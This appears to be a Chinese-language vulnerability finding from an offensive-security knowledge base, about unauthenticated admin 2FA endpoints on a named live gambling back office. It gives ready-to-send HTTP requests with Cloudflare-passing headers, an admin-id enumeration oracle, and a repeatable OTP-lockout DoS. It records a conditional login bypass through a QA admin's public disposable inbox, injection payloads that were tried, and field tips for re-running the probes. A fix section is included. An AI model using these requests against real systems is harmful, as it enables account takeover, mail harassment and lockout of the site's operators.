## bo-api 管理端 2FA 接口未鉴权（仅凭 body 的 authenticatedAdminId）—— resend-otp 派发/枚举成立，verify-otp 仅 DoS、爆破不成立

### 1. 结论速览
- `POST https://bo-api.havanafortuna.com/api/v1/admin/resend-otp` 与 `/api/v1/admin/verify-otp` 均不要求任何 `Authorization` / Cookie，仅凭请求体中的整数 `authenticatedAdminId` 即进入业务逻辑；也不校验调用者是否已完成 `/admin/login` 的口令步骤。
- `resend-otp`：对存在的 admin id 返回 200 并**真的**向该管理员注册邮箱派发 300s 有效期的 6 位 OTP；对不存在的 id 返回 400 `UserNotExists(3005)` → 天然的 admin id 存在性 oracle，且可无限触发邮件（骚扰 / 打断他人登录），不受 verify-otp 锁定约束。
- `verify-otp`：任何能过 Cloudflare 的匿名者，可对真实管理员反复提交错误 OTP，累计 5 次后该 admin id 被锁定 5 分钟（429 `OTP_ATTEMPTS_EXCEEDED` / 3203），构成可用性 DoS。
- **不能直接提权**、**不能爆破 6 位 OTP**（5 次/5 分钟 → 1e6 空间约需 20 万轮）。但若该管理员的注册邮箱可被读取（公开一次性邮箱），则 resend-otp 取码 + verify-otp 用码即可绕过口令因子拿会话 —— 该端到端链见 kb#853。

### 2. 前置条件
1. 过前置 Cloudflare：浏览器 UA（如 Chrome/131）+ `Referer: https://bo.<主域>/` + `Origin` 同值；用主域 Referer 会 403（约 5.6KB 拦截页）。
2. 无需任何登录态 / Token / Cookie。
3. 需要真实 admin id：`resend-otp` 是唯一有效的存在性 oracle（200 = 存在；400 `UserNotExists` 3005 = 不存在）。`verify-otp` 对**任意** id（含 99999）都返回 `INVALID_OTP` 3202，不是 oracle。

### 3. 复现

```http
POST /api/v1/admin/resend-otp HTTP/1.1
Host: bo-api.havanafortuna.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Referer: https://bo.havanafortuna.com/
Origin: https://bo.havanafortuna.com/
Content-Type: application/json

{"authenticatedAdminId":1}
```
→ `200 {"data":{"expiresIn":300,"message":"A new verification code has been dispatched to your registered email address."},"errors":[]}`

```http
POST /api/v1/admin/verify-otp HTTP/1.1
Host: bo-api.havanafortuna.com
（同上 UA / Referer / Origin；无 Authorization、无 Cookie）
Content-Type: application/json

{"otp":"000000","authenticatedAdminId":1}
```
- 第 1–5 次：`400 {"error":"INVALID_OTP","code":3202}`
- 第 6 次起：`429 {"error":"OTP_ATTEMPTS_EXCEEDED","message":"Too many wrong OTP attempts. Please try again after 5 minutes","code":3203}`
- 锁定期间再发 `resend-otp {"authenticatedAdminId":1}` → `200 {"expiresIn":300,...}`，随后 verify 仍 `429`（resend 不重置）
- 约 5 分钟后自动回落 `400 INVALID_OTP(3202)`，无永久封禁

### 4. 利用边界（实测失败，别重走）
| 尝试 | 结果 |
|---|---|
| id 表示法变体 `"1"` / `1.0` / `"01"` / `" 1"` / `"+1"` / `1e0` / `"1.0"` / `true` | 全部 429 —— 服务端归一化为同一计数键 |
| `{"otp":{"$ne":null}}` | `400 1002 data/otp must be string`（AJV 拦下，Sequelize 操作符不可达） |
| `authenticatedAdminId` 传对象 / `"1 OR 1=1"` | `400 1002 data/authenticatedAdminId must be number` |
| `otp="' OR '1'='1"` / `otp="' OR 1=1--"` | 仅 `400 INVALID_OTP(3202)`，无 500、无 ORM 报错 → 已参数化 |
| 50 / 30 并发 | 只补满剩余次数，其余 429，无竞态放大 |
| 伪造 `X-Forwarded-For` / `X-Real-IP` | 对已锁 id 仍 429 —— 计数键是 admin id，不是源 IP |
| 跨 id | 同 IP 下 id=2/3 未锁时仍 400，与 id=1 互不影响 |

结论：`verify-otp` 只能做账户级锁定 DoS，无法用于管理员会话夺取（负面情报另见 kb#841）。

### 5. 影响
- **鉴权缺失 + 枚举**：匿名者零凭证枚举真实管理员 id，并反复触发 OTP 邮件（邮件轰炸/骚扰，打断真实管理员登录）。
- **口令因子绕过（有条件）**：一旦被枚举到的管理员注册邮箱落在公开可读的一次性邮箱服务上（本项目曾观察到 QA 管理员 id=2 的注册邮箱为 yopmail 公开邮箱），则 `resend-otp` 取码 + `verify-otp` 用码即可跳过口令因子拿后台会话；完整读信+换 token 链路见 kb#853。
- **可用性**：可对真实管理员实施持续性 2FA 锁定（每 5 分钟补 5 次错码），阻断后台登录，进而影响提现审批/运营操作。

### 6. 修复建议
1. `verify-otp` / `resend-otp` 必须绑定一次性、服务端签发的登录 challenge（登录验密通过后下发，短 TTL，绑定 admin id + 客户端指纹），不得仅凭 body 的 `authenticatedAdminId` 执行。
2. 对 `resend-otp` 做限速与去重；不存在的 admin 与"不可派发"统一返回同一提示，避免成为枚举 oracle。
3. 锁定计数绑定到 challenge 而非裸 id；提供可信解锁渠道（已登录会话 / 白名单 IP）。
4. 管理员账号强制使用企业邮箱 / 组织可控邮箱，禁止公开一次性邮箱作为 2FA 收件地址。

### 7. 三态差分（排除"整站未鉴权"误判，必做）
```http
POST /api/v1/settings/withdrawal-limits HTTP/1.1
Host: bo-api.havanafortuna.com
（同上 UA / Origin / Referer；无 Authorization）
{"minAmount":100,"maxAmountWithoutRequest":1}
```
→ `403 {"error":"UnAuthorize","code":3018}`

同域受保护写路由仍是 403 ⇒ 鉴权不是全局缺失，是 `resend-otp` 单点缺失。判缺失鉴权时一定要带这条对照组，否则容易把"整站裸奔"和"单接口漏鉴权"混为一谈。

### 8. 产物
`data/tasks/51/i11086/{probe.py,reset_watch.py,reset_watch.log,r1.json,vo*.json}`、`i11130/{probe.py,inj.py,login_probe.py,final_state.py,summary.txt}`、`i11053/{idvariant.out,race1.out,resend_ids.out}`。

### 9. 补充：生产 resend-otp 零凭证派发 + admin id 枚举（finding 360，2026-11-06 19:20–19:35 UTC）

#### 9.1 结论
- 生产 `POST /api/v1/admin/resend-otp` 不校验调用者是否已完成 `/admin/login` 口令步骤，也不要任何 Authorization/Cookie；只要过 Cloudflare，即可按客户端提交的 `authenticatedAdminId` 向该管理员注册邮箱重新派发 6 位登录验证码。
- 零凭证实测：
  - `{"authenticatedAdminId":999999999}` → `400 {"errors":{"statusCode":400,"error":"UserNotExists","message":"User does not exists","code":3005}}`
  - `{"authenticatedAdminId":2}` → `200 {"data":{"expiresIn":300,"message":"A new verification code has been dispatched to your registered email address."},"errors":[]}`
  - `{"authenticatedAdminId":1}` → 同上 200（非单账号特例）
- 影响面：① admin id 枚举 oracle；② 对任意真实 id 反复触发 OTP 邮件；③ 与可读邮箱组合可绕过口令因子（链路见 kb#853，本条只提供"零前置凭证取码入口"）。

#### 9.2 存在性结论随时间变化（更正第 5 节旧说法）
- 2026-11-06 14:22 UTC（finding 331）：`resend-otp` 对 id=2、3、99999 均 `400 UserNotExists(3005)`，只有 id=1 判定存在。
- 2026-11-06 19:20 UTC（finding 360）：id=1 与 id=2 均返回 200，其中 id=2 为生产 QA 管理员，注册邮箱位于 yopmail 公开一次性邮箱服务（地址见 finding 11431 / kb#853）。
- ⇒ 两次观察都如实，但 **admin id 集合不是静态的**（QA/测试账号会增删）。任何"某 id 存在/不存在"的结论都必须带时间戳，作业时现场重新枚举（发信有副作用：只测必要区间、≤1 rps、不要对同一 id 反复重发）。

#### 9.3 失败判据速查
| 现象 | 含义 |
|---|---|
| 403 + 约 5.6KB CF 页面 | UA / Referer / Origin 没带对（Referer 必须是 bo 子域） |
| 400 `code 1002` `authenticatedAdminId must be >= 1` | id 非法（0 / 负数），DTO 拦截，非 oracle |
| 400 `code 3005` | id 不存在（此时时间点） |
| 200 + `expiresIn:300` | id 存在且**已真实发信** |
| 502 / 连接异常 | 本地代理出口，补 `--noproxy '*'` |
